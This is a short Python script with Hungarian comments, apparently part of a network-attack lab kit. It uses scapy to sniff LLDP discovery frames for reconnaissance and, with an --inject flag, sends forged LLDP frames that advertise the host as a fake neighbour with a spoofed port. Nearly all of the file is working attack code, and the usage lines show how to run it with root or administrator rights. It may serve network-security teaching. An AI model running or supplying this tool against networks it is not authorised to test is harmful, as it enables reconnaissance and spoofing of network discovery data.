#!/usr/bin/env python3
r"""LLDPDU-k passzív gyűjtése (rendszernév, port, képességek, menedzsment-IP),
plusz opcionálisan HAMIS LLDP-bejegyzés injektálása.
LLDP: IEEE-szabvány, ethertype 0x88CC, multicast 01:80:c2:00:00:0e.

Futtatás (Linux/macOS): sudo python attacker/lldp_recon.py eth0 [--inject]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\lldp_recon.py "Ethernet" [--inject]
"""
import sys
from scapy.all import sniff, Ether, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges

LLDP_DST, LLDP_ETHTYPE = "01:80:c2:00:00:0e", 0x88CC

def build_fake_lldp(our_mac):
    chassis = b"\x02\x07\x04" + bytes.fromhex(our_mac.replace(":", ""))
    port = b"\x04\x05\x03\x00\x12\x46\x61\x30\x2f\x38"
    ttl = b"\x06\x02\x00\x78"
    return chassis + port + ttl + b"\x00"

def show_lldp(pkt):
    print(f"[+] LLDPDU látva: {pkt[Ether].src}, {len(pkt)} bájt")
    print("    Payload (első 64 bájt):", bytes(pkt)[:64].hex())

def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    our_mac = mac_of(iface)
    if "--inject" in sys.argv:
        frame = Ether(dst=LLDP_DST, src=our_mac, type=LLDP_ETHTYPE) / \
                build_fake_lldp(our_mac)
        print(f"[*] Hamis LLDPDU injektálása (chassis = {our_mac})...")
        for _ in range(5):
            sendp(frame, verbose=0, iface=iface)
    print(f"[*] LLDP-figyelés a(z) {iface}-n 30 mp-ig...")
    sniff(iface=iface, lfilter=lambda p: Ether in p and p[Ether].type == LLDP_ETHTYPE,
          prn=show_lldp, store=0, timeout=30)

if __name__ == "__main__":
    main()
